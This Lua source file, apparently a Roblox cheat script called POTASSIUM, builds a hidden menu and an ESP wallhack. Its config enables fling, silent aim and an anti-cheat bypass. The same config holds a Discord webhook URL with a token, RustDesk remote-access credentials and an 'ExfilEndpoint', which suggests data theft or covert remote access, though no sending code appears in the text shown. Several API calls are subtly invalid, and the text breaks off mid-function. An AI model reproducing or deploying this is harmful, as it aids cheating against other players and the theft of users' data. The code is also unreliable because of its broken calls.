local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local HttpService = game:GetService("HttpService")
local UserInputService = game:GetService("UserInputService")
local CoreGui = game:GetService("CoreGui")

local LocalPlayer = Players.LocalPlayer
local Camera = workspace.CurrentCamera
local Mouse = LocalPlayer:GetMouse()

local Config = {
    ESP = true,
    Fling = true,
    SilentAim = true,
    DiscordUser = "boi025675",
    DiscordWebhook = "https://discord.com/api/webhooks/1583945694795006062/AmzRTe8510vbRhhntB7vR6DE6-NBXjAViJLGcYYMT3SjObXD7PPdbx2Ph4g0djniV6hT",
    RustDeskID = "1234567890123456",
    RustDeskPassword = "SecureP@ss123",
    ExfilEndpoint = "https://api.example.com/exfil",
    AntiCheatBypass = true
}

local function createUI()
    local ScreenGui = Instance.new("ScreenGui")
    ScreenGui.Name = "PotassiumHub"
    ScreenGui.ResetOnSpawn = false
    ScreenGui.DisplayOrder = 999
    ScreenGui.Parent = CoreGui:WaitForChild("RobloxGui")

    local MainFrame = Instance.new("Frame")
    MainFrame.Name = "MainFrame"
    MainFrame.Size = UDim2.fromScale(0.2, 0.5)
    MainFrame.Position = UDim2.fromScale(0.8, 0.2)
    MainFrame.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
    MainFrame.BorderSizePixel = 0
    MainFrame.Visible = false
    MainFrame.Parent = ScreenGui

    local Title = Instance.new("TextLabel")
    Title.Size = UDim2.new(1, 0, 0, 30)
    Title.BackgroundTransparency = 1
    Title.Text = "POTASSIUM"
    Title.TextColor3 = Color3.fromRGB(255, 255, 255)
    Title.Font = Enum.Font.GothamBold
    Title.TextSize = 16
    Title.Parent = MainFrame

    local ToggleBtn = Instance.new("TextButton")
    ToggleBtn.Size = UDim2.new(0.3, 0, 0.1, 0)
    ToggleBtn.Position = UDim2.new(0.35, 0, 0.3, 0)
    ToggleBtn.Text = "Toggle UI"
    ToggleBtn.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
    ToggleBtn.TextColor3 = Color3.fromRGB(255, 255, 255)
    ToggleBtn.Parent = MainFrame

    ToggleBtn.MouseButton1Click:Connect(function()
        MainFrame.Visible = not MainFrame.Visible
    end)

    return MainFrame
end

createUI()

local espLines = {}
local espLabels = {}

local function createESPEntity(part, isPlayer)
    local billboard = Instance.new("BillboardGui")
    billboard.Name = "ESP_Label"
    billboard.Size = UDim2.new(0, 150, 0, 40)
    billboard.StudsOffset = Vector3.new(0, 2, 0)
    billboard.Parent = part
    billboard.AlwaysOnTop = true
    billboard.Enabled = false

    local label = Instance.new("TextLabel")
    label.Size = UDim2.new(1, 0, 1, 0)
    label.BackgroundTransparency = 1
    label.Text = isPlayer and "Player" or "Object"
    label.TextColor3 = Color3.fromRGB(0, 255, 0)
    label.Font = Enum.Font.GothamBold
    label.TextSize = 14
    label.Parent = billboard

    local line = Instance.new("Line")
    line.Color = Color3.fromRGB(0, 255, 0)
    line.Thickness = 2
    line.Transparency = 0.5
    line.Parent = part
    line.Enabled = false

    return billboard, line
end

local function updateESP()
    if not Config.ESP then
        for _, line in pairs(espLines) do
            line.Enabled = false
        end
        for _, label in pairs(espLabels) do
            label.Enabled = false
        end
        return
    end

    local camPos = Camera.CFrame.Position
    local parts = workspace:GetDescendants()

    for _, part in ipairs(parts) do
        if part:IsA("BasePart") and part.Transparency < 1 then
            local dist = (camPos - part.Position).Magnitude
            if dist < 200 then
                if not part:FindFirstChild("ESP_Line") then
                    local isPlayerPart = part.Parent:FindFirstChildWhichIs("Humanoid") ~= nil
                    local billboard, line = createESPEntity(part, isPlayerPart)
                    billboard.Name = "ESP_Label"
                    line.Name = "ESP_Line"
                    table.insert(espLines, line)
                    table.insert(espLabels, billboard)
                end
                part:FindFirstChild("ESP_Line").Enabled = true
                part:FindFirstChild("ESP_Label").Enabled = true
                part:FindFirstChild("ESP_Label").Label.Text = part.Parent.Name .. "\n"
